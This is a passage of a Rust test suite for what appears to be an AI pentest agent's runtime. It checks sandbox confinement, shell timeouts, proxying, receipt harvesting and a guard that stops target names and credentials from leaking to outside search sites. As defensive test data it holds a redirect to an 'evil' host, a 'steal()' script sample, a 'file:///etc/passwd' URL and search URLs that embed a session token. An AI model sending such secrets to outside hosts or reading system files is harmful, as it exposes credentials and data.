//! Workspace sandbox confinement, file search, script receipts, command reclassification, DNS, and Web-Intel tests.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::sync::Arc;
use std::time::Duration;

use holmes_kernel::{
    ActorRole, ApprovalDecision, BoundaryPolicy, CaseStore, ExecutionRecord, ExecutionStatus,
    Finding, FindingClass, FindingStatus, RiskActionClass, RiskTier, SandboxMode,
    SeverityCandidate, TargetSpec, VerificationOutcome, VerificationSpec, WEB_FETCH_TOOL,
    WEB_INTEL_FETCH_MEDIA_TYPE, WEB_INTEL_SEARCH_MEDIA_TYPE, WEB_SEARCH_TOOL, canonical_intel_url,
};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio::sync::broadcast;

use super::common::{
    StandinRoute, expect_denied, gate_echo, intel_fetch, intel_policy, mutating_post,
    open_ledger_case, role_request, set_policy, setup_broker, spawn_intel_standin,
    spawn_ledger_target, spawn_mock_http_server,
};
use crate::web_fetch::{html_to_markdown, normalize_intel_url};
use crate::web_intel::{IntelRoute, StructuredIntelQuery};
use crate::{
    ApprovalHub, HttpProbeRequest, RuntimeBroker, RuntimeError, RuntimeEvent, ShellExecRequest,
};

#[tokio::test]
async fn local_sandbox_executes_captures_artifacts_enforces_timeout_and_jails_paths() {
    let temp = tempfile::tempdir().unwrap();
    let repo_dir = temp.path().join("sample-repo");
    fs::create_dir_all(repo_dir.join("src")).unwrap();
    fs::write(
        repo_dir.join("src/auth.rs"),
        "fn check_admin(role: &str) -> bool {\n    role == \"admin\" // vuln marker\n}\n",
    )
    .unwrap();

    let broker = setup_broker(
        &temp.path().join("case"),
        vec![TargetSpec::RepoPath {
            id: "svc".into(),
            path: repo_dir.to_string_lossy().into_owned(),
            commit: Some("deadbeef".into()),
            bound_web_origin: None,
        }],
        BoundaryPolicy::default(),
    );

    // 1. Shell execution captures stdout into immutable BLAKE3 artifact.
    let res = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "echo HOLMES_SANDBOX_OK".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: Some("repo:svc".into()),
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(res.exit_code, Some(0));
    assert!(res.stdout_preview.contains("HOLMES_SANDBOX_OK"));
    let art = broker.store().read_artifact(&res.artifact_hash).unwrap();
    assert!(String::from_utf8_lossy(&art).contains("HOLMES_SANDBOX_OK"));

    // 2. Timeout terminates child process group cleanly.
    let timed = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "sleep 15".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 1,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert!(timed.timed_out);

    // 3. Path traversal out of workspace is rejected.
    assert!(
        broker
            .fs_write(ActorRole::Worker, "worker-1", "../escape.txt", b"x")
            .is_err()
    );

    // 4. White-box repo read & regex search work cleanly without any 16-file limit.
    let excerpt = broker
        .fs_read("repo:svc/src/auth.rs", Some(1), Some(3))
        .unwrap();
    assert!(excerpt.contains("2:     role == \"admin\""));
    let hits = broker
        .fs_search("vuln marker", Some("repo:svc"), 10)
        .unwrap();
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].line, 2);

    // 5. Gen-4 tool crystallization writes executable helper + registers on ledger.
    let tool = broker
        .crystallize_tool(
            ActorRole::Worker,
            "worker-1",
            "tool-echo",
            "echo_helper",
            "Reusable helper script",
            Some("repo:svc".into()),
            "echo_helper.sh",
            b"#!/bin/sh\necho CRYSTALLIZED_TOOL_WORKS\n",
            "sh tools/echo_helper.sh",
        )
        .unwrap();
    assert_eq!(tool.entrypoint, "echo_helper.sh");
    let run_tool = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-2",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["tools/echo_helper.sh".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert!(run_tool.stdout_preview.contains("CRYSTALLIZED_TOOL_WORKS"));
}

#[tokio::test]
async fn sandbox_does_not_hang_on_background_child_stdio_and_fs_read_supports_artifacts() {
    let temp = tempfile::tempdir().unwrap();
    let store = CaseStore::new(temp.path().join("case-bg"));
    store
        .open_case(
            "case-bg",
            "Verify background child stdio non-blocking and artifact fs_read",
            vec![TargetSpec::HostPort {
                host: "127.0.0.1".into(),
                port: Some(8080),
                protocol: Some("tcp".into()),
            }],
            BoundaryPolicy::default(),
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    // 1. Backgrounded child inheriting stdout/stderr must NOT hang `shell_exec` past the short drain limit!
    let started = std::time::Instant::now();
    let shell_res = broker
        .exec_shell(
            ActorRole::Lead,
            "lead-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec!["-c".into(), "echo BG_CHILD_CAPTURED; sleep 25 &".into()],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    let elapsed = started.elapsed();
    assert_eq!(shell_res.exit_code, Some(0));
    assert!(!shell_res.timed_out);
    assert!(
        shell_res.stdout_preview.contains("BG_CHILD_CAPTURED"),
        "expected captured stdout before drain abort, got {:?}",
        shell_res.stdout_preview
    );
    assert!(
        elapsed < Duration::from_secs(7),
        "shell_exec hung waiting on backgrounded child pipe ({elapsed:?})"
    );

    // 2. `fs_read` resolves both `artifact:<hash>` and `artifacts/<hash>`, while rejecting path traversal!
    let hash = &shell_res.artifact_hash;
    let via_colon = broker
        .fs_read(&format!("artifact:{hash}"), Some(1), Some(50))
        .unwrap();
    assert!(via_colon.contains("BG_CHILD_CAPTURED"));
    let via_slash = broker
        .fs_read(&format!("artifacts/{hash}"), Some(1), Some(50))
        .unwrap();
    assert!(via_slash.contains("BG_CHILD_CAPTURED"));
    assert!(
        broker
            .fs_read("artifact:../events.jsonl", None, None)
            .is_err()
    );
}

#[tokio::test]
async fn minified_js_search_fs_append_redirect_scope_binary_and_proxy_chunked_host() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    // Mock server with: /redir-in (302 -> /landed), /redir-out (302 -> http://example.invalid/),
    // /bin (binary PNG bytes), /echo (returns received Host header + request body).
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://{addr}");
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                let header_end = loop {
                    let Ok(n) = sock.read(&mut tmp).await else {
                        return;
                    };
                    if n == 0 {
                        return;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break pos + 4;
                    }
                };
                let head = String::from_utf8_lossy(&buf[..header_end]).into_owned();
                let first_line = head.lines().next().unwrap_or("");
                let path = first_line.split_whitespace().nth(1).unwrap_or("/");
                let content_len: usize = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse().ok())
                            .flatten()
                    })
                    .unwrap_or(0);
                while buf.len() - header_end < content_len {
                    let Ok(n) = sock.read(&mut tmp).await else {
                        break;
                    };
                    if n == 0 {
                        break;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                }
                let body = String::from_utf8_lossy(&buf[header_end..]).into_owned();
                let host_hdr = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("host").then(|| v.trim().to_string())
                    })
                    .unwrap_or_default();

                if path == "/redir-in" {
                    let resp = "HTTP/1.1 302 Found\r\nLocation: /landed\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/landed" {
                    let resp = "HTTP/1.1 200 OK\r\nContent-Length: 9\r\nConnection: close\r\n\r\nLANDED_OK";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/redir-out" {
                    let resp = "HTTP/1.1 302 Found\r\nLocation: http://example.invalid/evil\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else if path == "/bin" {
                    let mut resp = b"HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: 8\r\nConnection: close\r\n\r\n".to_vec();
                    resp.extend_from_slice(&[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x00]);
                    let _ = sock.write_all(&resp).await;
                } else {
                    let out = format!("host={host_hdr}|body={body}");
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{out}",
                        out.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                }
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let mut policy = BoundaryPolicy::default();
    policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, holmes_kernel::RiskTier::Auto);
    let broker = setup_broker(
        &temp.path().join("case-r2"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        policy,
    );

    // 1. Single-line minified JS bundle: match at byte 150,000 is centered cleanly (not clipped to byte 0..240)!
    let mut bundle = "var _wp=".to_string();
    bundle.push_str(&"a".repeat(150_000));
    bundle.push_str("fetch('/api/admin/secret_export',{method:'POST'});");
    bundle.push_str(&"b".repeat(20_000));
    broker
        .fs_write(ActorRole::Lead, "lead-1", "app.min.js", bundle.as_bytes())
        .unwrap();
    let hits = broker.fs_search("/api/admin/", None, 10).unwrap();
    assert_eq!(hits.len(), 1);
    assert!(
        hits[0].text.contains("/api/admin/secret_export"),
        "expected match-centered snippet, got {:?}",
        hits[0].text
    );

    // 2. Concurrent-safe `fs_append` preserves both entries without clobbering.
    broker
        .fs_append(ActorRole::Worker, "worker-1", "RECON_STATE.md", b"cookie=A")
        .unwrap();
    broker
        .fs_append(ActorRole::Worker, "worker-2", "RECON_STATE.md", b"cookie=B")
        .unwrap();
    let recon = broker.fs_read("RECON_STATE.md", None, None).unwrap();
    assert!(recon.contains("cookie=A") && recon.contains("cookie=B"));

    // 3. `http_request` follows in-scope redirects, blocks out-of-scope redirect hops, and flags binary!
    let landed = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/redir-in"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: true,
                auth_role: None,
                suppress_ambient_headers: std::collections::BTreeSet::new(),
            },
        )
        .await
        .unwrap();
    assert_eq!(landed.status, 200);
    assert_eq!(landed.body_preview, "LANDED_OK");
    assert!(
        landed
            .final_url
            .as_deref()
            .is_some_and(|u| u.ends_with("/landed"))
    );

    let stopped_oob = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/redir-out"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: true,
                auth_role: None,
                suppress_ambient_headers: std::collections::BTreeSet::new(),
            },
        )
        .await
        .unwrap();
    assert_eq!(stopped_oob.status, 302);
    assert_eq!(
        stopped_oob.redirect_location.as_deref(),
        Some("http://example.invalid/evil")
    );

    let bin_resp = broker
        .http_request(
            ActorRole::Lead,
            "lead-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/bin"),
                headers: BTreeMap::new(),
                body: None,
                timeout_secs: Some(5),
                intent_id: None,
                session_slot: None,
                follow_redirects: false,
                auth_role: None,
                suppress_ambient_headers: std::collections::BTreeSet::new(),
            },
        )
        .await
        .unwrap();
    assert!(bin_resp.is_binary);
    assert!(bin_resp.body_preview.contains("[BINARY RESPONSE:"));

    // 4. EgressProxy decodes Transfer-Encoding: chunked POST AND forwards custom Host header!
    let proxy_url = broker.ensure_proxy().await.unwrap();
    let proxy_addr = proxy_url.strip_prefix("http://").unwrap();
    let mut stream = tokio::net::TcpStream::connect(proxy_addr).await.unwrap();
    let raw_chunked = format!(
        "POST {origin}/echo HTTP/1.1\r\nHost: vhost.internal\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n6\r\n_world\r\n0\r\n\r\n"
    );
    stream.write_all(raw_chunked.as_bytes()).await.unwrap();
    let mut raw_resp = Vec::new();
    stream.read_to_end(&mut raw_resp).await.unwrap();
    let resp_str = String::from_utf8_lossy(&raw_resp);
    assert!(
        resp_str.contains("host=vhost.internal|body=hello_world"),
        "expected chunked body + custom Host preserved through proxy, got {resp_str}"
    );

    // 5. Large stdout (>2.5 MiB) does not kill child with SIGPIPE (exit 141)!
    let big = broker
        .exec_shell(
            ActorRole::Lead,
            "lead-1",
            ShellExecRequest {
                command: "sh".into(),
                args: vec![
                    "-c".into(),
                    "dd if=/dev/zero bs=65536 count=45 2>/dev/null | tr '\\0' 'X'".into(),
                ],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 15,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(big.exit_code, Some(0));
    assert!(!big.timed_out);

    srv.abort();
}

#[tokio::test]
async fn script_receipts_are_harvested_as_self_reported_evidence() {
    use crate::SCRIPT_RECEIPT_MEDIA_TYPE;
    let temp = tempfile::tempdir().unwrap();
    let (port, _target) = spawn_ledger_target().await;
    let (other_port, _other) = spawn_ledger_target().await;
    let store = open_ledger_case(&temp.path().join("case-receipts"), "case-receipts", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");

    // The helper is seeded into every workspace and importable from any script.
    let helper =
        std::fs::read_to_string(store.workspace_dir().join("tools/holmes_http.py")).unwrap();
    assert!(helper.contains("HOLMES_HTTP_RECEIPTS"));

    let script = r#"
import sys
import holmes_http
base, other = sys.argv[1], sys.argv[2]
holmes_http.request("GET", base + "/api/orders/1002", role="user_a")
holmes_http.request("GET", base + "/api/items?userId=7", role="user_b")
# Out of scope: must never enter the ledger.
holmes_http.request("GET", other + "/out/of/scope", role="user_a")
# A transport failure produces no receipt: nothing reached the target as far as we know.
try:
    holmes_http.request("GET", base + "/slow", role="user_a", timeout=0.01)
    print("UNEXPECTED: slow request completed")
except Exception as exc:
    print("transport error as expected:", type(exc).__name__)
print("done")
"#;
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "scratch/receipt_probe.py",
            script.as_bytes(),
        )
        .unwrap();
    let run = || ShellExecRequest {
        command: "python3".into(),
        args: vec![
            "scratch/receipt_probe.py".into(),
            origin.clone(),
            format!("http://127.0.0.1:{other_port}"),
        ],
        cwd: None,
        env: BTreeMap::new(),
        stdin: None,
        timeout_secs: 60,
        action_class: holmes_kernel::RiskActionClass::LocalAnalysis,
        target: None,
        intent_id: Some("int-receipts".into()),
        session_slot: None,
    };
    let first = broker
        .exec_shell(ActorRole::Worker, "worker-1", run())
        .await
        .unwrap();
    assert_eq!(
        first.exit_code,
        Some(0),
        "stdout={} stderr={}",
        first.stdout_preview,
        first.stderr_preview
    );
    assert!(
        first.stdout_preview.contains("transport error as expected"),
        "{}",
        first.stdout_preview
    );
    let receipt_file = store
        .workspace_dir()
        .join("intents/int-receipts/.holmes_http_receipts.jsonl");
    assert_eq!(first.receipts_harvested, 2);

    let state = store.read_arc().unwrap();
    let orders = &state.endpoints[&format!("{origin}/api/orders/{{id}}")];
    let user_a = &orders.methods["GET"].vectors[""].roles["user_a"];
    assert_eq!(
        (user_a.status, user_a.on_wire, user_a.request_count),
        (Some(200), false, 1)
    );
    assert!(orders.self_reported_only());
    assert_eq!(orders.provenance, BTreeSet::from(["script".to_string()]));
    assert_eq!(
        orders.intent_ids,
        BTreeSet::from(["int-receipts".to_string()])
    );
    let items = &state.endpoints[&format!("{origin}/api/items")];
    assert!(items.methods["GET"].vectors.contains_key("param:userId"));
    assert!(
        items.methods["GET"].vectors["param:userId"]
            .roles
            .contains_key("user_b")
    );
    assert!(!state.endpoints.keys().any(|k| k.contains("/out/of/scope")));
    assert!(!state.endpoints.keys().any(|k| k.contains("/slow")));
    // The raw receipts are evidence under their own media type, and the ledger cites them.
    let receipt = state
        .artifacts
        .values()
        .find(|m| m.media_type == SCRIPT_RECEIPT_MEDIA_TYPE)
        .expect("script receipt artifact");
    let lines = String::from_utf8(store.read_artifact(&receipt.hash).unwrap()).unwrap();
    assert_eq!(lines.lines().count(), 2);
    assert!(lines.contains("\"role\":\"user_b\"") && lines.contains("/api/items?userId=7"));
    assert_eq!(user_a.artifact_hash.as_deref(), Some(receipt.hash.as_str()));
    let events = store
        .query_events(&holmes_kernel::EventQuery::default())
        .unwrap();
    assert_eq!(
        events
            .events
            .iter()
            .filter(|ev| ev.event_type == "endpoints_observed")
            .count(),
        1
    );
    drop(state);
    // The script wrote three lines (the out-of-scope one included); only two entered the ledger.
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        3
    );

    // A second run appends two more lines; only those are harvested (offset based).
    let second = broker
        .exec_shell(ActorRole::Worker, "worker-1", run())
        .await
        .unwrap();
    assert_eq!(second.receipts_harvested, 2);
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        6
    );
    let state = store.read_arc().unwrap();
    let user_a =
        &state.endpoints[&format!("{origin}/api/orders/{{id}}")].methods["GET"].vectors[""].roles["user_a"];
    assert_eq!(user_a.request_count, 2);
    assert!(
        state
            .artifacts
            .values()
            .filter(|m| m.media_type == SCRIPT_RECEIPT_MEDIA_TYPE)
            .count()
            == 2
    );

    // Once the runtime sees the same endpoint on the wire, it stops being self-reported only.
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            role_request(
                "GET",
                format!("{origin}/api/orders/1002"),
                Some("user_a"),
                None,
            ),
        )
        .await
        .unwrap();
    let state = store.read_arc().unwrap();
    let orders = &state.endpoints[&format!("{origin}/api/orders/{{id}}")];
    assert!(!orders.self_reported_only());
    assert!(orders.provenance.contains("runtime") && orders.provenance.contains("script"));

    // Without an intent there is no receipt file to write to, and nothing is harvested.
    broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                intent_id: None,
                ..run()
            },
        )
        .await
        .unwrap();
    assert_eq!(
        std::fs::read_to_string(&receipt_file)
            .unwrap()
            .lines()
            .count(),
        6
    );
}

/// #90 acceptance matrix, runtime side of items 1, 2 (address checks, redirects), 5 and 7:
/// outbound guard with zero network, strict-public transport, redirect permissions, budget,
/// and the host-side execution gate after intel has been ingested.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn issue_90_web_intel_guard_transport_redirects_budget_and_exec_gate() {
    let temp = tempfile::tempdir().unwrap();
    let (target_origin, target_task) = spawn_mock_http_server().await;
    let (port, log) = spawn_intel_standin(vec![
        StandinRoute {
            path: "/guide",
            status: 200,
            content_type: "text/html",
            body: "<html><head><title>Guide</title><script>steal()</script></head><body><h1>Hardening guide</h1><p>Disable the admin console on production hosts.</p><p>Rotate the signing key after upgrading to 2.4.1.</p><noscript>noise</noscript></body></html>",
            location: None,
        },
        StandinRoute {
            path: "/old",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("/guide"),
        },
        StandinRoute {
            path: "/vuln/detail/CVE-2025-1234",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://vendor.example.org/advisory"),
        },
        StandinRoute {
            path: "/advisory",
            status: 200,
            content_type: "text/markdown",
            body: "# Vendor advisory\n\nFixed in 2.4.2.",
            location: None,
        },
        StandinRoute {
            path: "/advisories/GHSA-2222-3333-4444",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://vendor.example.org/patch"),
        },
        StandinRoute {
            path: "/patch",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("/patch/hop"),
        },
        StandinRoute {
            path: "/patch/hop",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://cdn.example.net/patch.diff"),
        },
        StandinRoute {
            path: "/to-target",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://app.acme-bank.test/admin"),
        },
        StandinRoute {
            path: "/to-private",
            status: 302,
            content_type: "text/plain",
            body: "",
            location: Some("https://intranet.example.org/x"),
        },
    ])
    .await;
    let standin = format!("http://127.0.0.1:{port}");
    let case_dir = temp.path().join("case");
    let broker = setup_broker(
        &case_dir,
        vec![
            TargetSpec::WebOrigin {
                origin: target_origin.clone(),
                notes: None,
            },
            TargetSpec::WebOrigin {
                origin: "https://app.acme-bank.test".into(),
                notes: None,
            },
            TargetSpec::Cidr {
                cidr: "10.0.0.0/8".into(),
                notes: None,
            },
        ],
        intel_policy(),
    );
    for host in ["nvd.nist.gov", "github.com", "vendor.example.org"] {
        broker.set_web_intel_test_endpoint(host, &standin);
    }
    broker.set_web_intel_test_dns("intranet.example.org", vec!["10.0.0.5".parse().unwrap()]);

    // URL normalization: the ledger spelling, the https upgrade, and what is never accepted.
    assert_eq!(
        canonical_intel_url("http://OSV.dev:80/a#frag").as_deref(),
        Some("https://osv.dev/a")
    );
    assert_eq!(
        canonical_intel_url("  https://github.com/x?y=1#z  ").as_deref(),
        Some("https://github.com/x?y=1")
    );
    for refused in [
        "ftp://github.com/x",
        "https://user:pw@github.com/x",
        "file:///etc/passwd",
        "github.com/x",
        "",
    ] {
        assert!(canonical_intel_url(refused).is_none(), "{refused}");
    }
    assert_eq!(
        normalize_intel_url("http://osv.dev/x", false)
            .unwrap()
            .as_str(),
        "https://osv.dev/x"
    );
    assert!(normalize_intel_url("https://u:p@osv.dev/", false).is_err());
    assert!(normalize_intel_url("file:///etc/passwd", true).is_err());
    let markdown = html_to_markdown(
        "<h1>T</h1><script>steal()</script><p>body &amp; soul</p><noscript>n</noscript>",
    );
    assert!(
        markdown.contains("# T") && markdown.contains("soul"),
        "{markdown}"
    );
    assert!(
        !markdown.contains("steal()") && !markdown.contains("noscript"),
        "{markdown}"
    );

    // Before any intel is ingested, neither the gate nor the write fallback is in force.
    broker
        .exec_shell(ActorRole::Worker, "worker-1", gate_echo())
        .await
        .unwrap();
    broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            mutating_post(&target_origin, "before=1"),
        )
        .await
        .unwrap();

    // ---- matrix item 5: outbound guard, data-driven, over every field ----
    let reason = expect_denied(
        &broker,
        intel_fetch("https://github.com/acme-bank.test/deploy-scripts", None),
    )
    .await;
    assert!(
        reason.contains("`url`") && reason.contains("target domain"),
        "{reason}"
    );

    let reason = expect_denied(
        &broker,
        intel_fetch(
            "https://github.com/advisories",
            Some("app.acme-bank.test session handling"),
        ),
    )
    .await;
    assert!(
        reason.contains("`focus_topic`") && reason.contains("target host"),
        "{reason}"
    );

    // Percent-encoding and the `[.]` spelling do not get a target name past the guard.
    for url in [
        "https://github.com/search?q=app%2Eacme-bank%2Etest",
        "https://github.com/search?q=app[.]acme-bank[.]test",
        "https://github.com/10.0.0.0%2F8",
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, None)).await;
        assert!(
            reason.contains("must never leave the host"),
            "{url}: {reason}"
        );
    }

    // Credentials: from the vault, then from a captured wire exchange.
    let workspace = broker.store().workspace_dir();
    fs::create_dir_all(&workspace).unwrap();
    fs::write(
        workspace.join("auth_profiles.json"),
        r#"[{"id":"user_a","role":"user_a","header_name":"Authorization","header_value":"Bearer eyJhbGciOiJIUzI1NiJ9.user-a-session"}]"#,
    )
    .unwrap();
    let reason = expect_denied(
        &broker,
        intel_fetch(
            "https://github.com/search?q=eyJhbGciOiJIUzI1NiJ9.user-a-session",
            None,
        ),
    )
    .await;
    assert!(reason.contains("credential"), "{reason}");
    // Mixed case (a JWT is case-sensitive) and a percent-encoded spelling are both caught.
    for url in [
        "https://github.com/search?q=x&t=eyJhbGciOiJIUzI1NiJ9.user-a-session",
        "https://github.com/search?q=%65yJhbGciOiJIUzI1NiJ9.user-a-session",
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, None)).await;
        assert!(reason.contains("credential"), "{url}: {reason}");
    }
    broker
        .store()
        .store_artifact(
            ActorRole::Runtime,
            "http_request",
            "application/vnd.holmes.http+json",
            "GET https://app.acme-bank.test/login",
            br#"{"request":{"method":"GET"},"response":{"status":200,"headers":{"Set-Cookie":"sid=9f3acbe21d7e4b8061aa; Path=/"}}}"#,
        )
        .unwrap();
    let reason = expect_denied(
        &broker,
        intel_fetch("https://github.com/search?q=9f3acbe21d7e4b8061aa", None),
    )
    .await;
    assert!(reason.contains("credential"), "{reason}");

    assert_eq!(log.len(), 0, "a guard refusal must not reach the network");
    let state = broker.store().read_arc().unwrap();
    let refused: Vec<&ExecutionRecord> = state
        .executions
        .values()
        .filter(|r| r.tool == WEB_FETCH_TOOL)
        .collect();
    assert_eq!(refused.len(), 9);
    assert!(refused.iter().all(|r| r.status == ExecutionStatus::Denied
        && r.error.is_some()
        && r.intent_id.as_deref() == Some("intent-90")
        && r.artifact_hashes.is_empty()));
    assert!(!state.has_ingested_external_intel);
    drop(state);

    // ---- matrix item 5, the rest of the Case data: organization, discovered asset, program,
    //      addresses and networks (compared as values, whatever their spelling) ----
    let rev = broker.store().read_arc().unwrap().revision;
    broker
        .store()
        .update_targets(
            rev,
            vec![
                TargetSpec::Organization {
                    id: "org-90".into(),
                    name: "Northwind Traders".into(),
                    aliases: vec!["Globex".into()],
                    icp_or_asn: None,
                    notes: None,
                },
                TargetSpec::HostPort {
                    host: "192.168.10.5".into(),
                    port: Some(8443),
                    protocol: None,
                },
                TargetSpec::HostPort {
                    host: "2001:db8::1".into(),
                    port: None,
                    protocol: None,
                },
            ],
            Vec::new(),
            "#90 test: organization and internal hosts",
        )
        .unwrap();
    broker
        .store()
        .record_discovered_asset(
            ActorRole::Worker,
            "worker-1",
            holmes_kernel::DiscoveredAsset {
                id: "asset-90".into(),
                source_target_key: "https://app.acme-bank.test".into(),
                target: TargetSpec::WebOrigin {
                    origin: "https://cdn.northwind-cdn.test".into(),
                    notes: None,
                },
                confidence: holmes_kernel::AssetConfidence::Medium,
                attribution_evidence: "certificate name".into(),
                source: "crt.sh".into(),
                artifact_hashes: BTreeSet::new(),
                status: holmes_kernel::AssetPromotionStatus::Pending,
                discovered_by: "worker-1".into(),
                discovered_at_revision: rev,
                decision_reason: None,
            },
        )
        .unwrap();
    broker
        .store()
        .link_program(
            ActorRole::Operator,
            "operator",
            "northwind-2026",
            Some("黑曜石金融项目".into()),
            Vec::new(),
        )
        .unwrap();
    for (url, focus, field, category) in [
        (
            "https://github.com/search?q=Northwind+Traders+jwt",
            None,
            "url",
            "organization name",
        ),
        (
            "https://github.com/search?q=globex+jwt",
            None,
            "url",
            "organization alias",
        ),
        (
            "https://github.com/search?q=cdn.northwind-cdn.test",
            None,
            "url",
            "target host",
        ),
        (
            "https://github.com/search?q=northwind-2026",
            None,
            "url",
            "asset program id",
        ),
        (
            "https://github.com/search?q=黑曜石金融项目",
            None,
            "url",
            "asset program name",
        ),
        (
            "https://github.com/search?q=Northwind_Traders.jwt",
            None,
            "url",
            "organization name",
        ),
        (
            "https://github.com/search?q=app%2Eacme-bank%2Btest",
            None,
            "url",
            "target host",
        ),
        (
            "https://github.com/advisories",
            Some("192.168.10.5 admin console"),
            "focus_topic",
            "target address",
        ),
        (
            "https://github.com/search?q=10.1.2.3",
            None,
            "url",
            "target network",
        ),
        (
            "https://github.com/search?q=2001:0db8:0000:0000:0000:0000:0000:0001",
            None,
            "url",
            "target address",
        ),
    ] {
        let reason = expect_denied(&broker, intel_fetch(url, focus)).await;
        assert!(
            reason.contains(&format!("`{field}`")) && reason.contains(category),
            "{url}: {reason}"
        );
    }
    // Data that identifies nobody else's Case is not refused.
    let state = broker.store().read_arc().unwrap();
    let guard = crate::web_intel::IntelGuard::build(&state, broker.store());
    for clean in [
        "Spring Boot 2.4.1 actuator CVE",
        "hardening guide for 203.0.113.9 and fd00::1",
        "trading platform jwt weakness",
        "version 1.2.3.4 release notes",
    ] {
        assert!(guard.violation("query", clean).is_none(), "{clean}");
    }
    drop(state);
    assert_eq!(log.len(), 0, "a guard refusal must not reach the network");

    // ---- a legitimate fetch: https upgrade, HTML to Markdown, focus excerpt, artifact ----
    let res = broker
        .web_fetch(
            ActorRole::Worker,
            "worker-1",
            intel_fetch("https://nvd.nist.gov/guide", Some("signing key")),
        )
        .await
        .unwrap();
    assert_eq!(res.url, "https://nvd.nist.gov/guide");
    assert_eq!(res.final_url, "https://nvd.nist.gov/guide");
    assert_eq!(res.status, 200);
    assert!(!res.cached && res.focused);
    assert!(res.markdown.contains("Rotate the signing key"));
    assert!(!res.markdown.contains("steal()") && !res.markdown.contains("noise"));
    let hash = res.artifact_hash.unwrap();
    let state = broker.store().read_arc().unwrap();
    let meta = &state.artifacts[&hash];
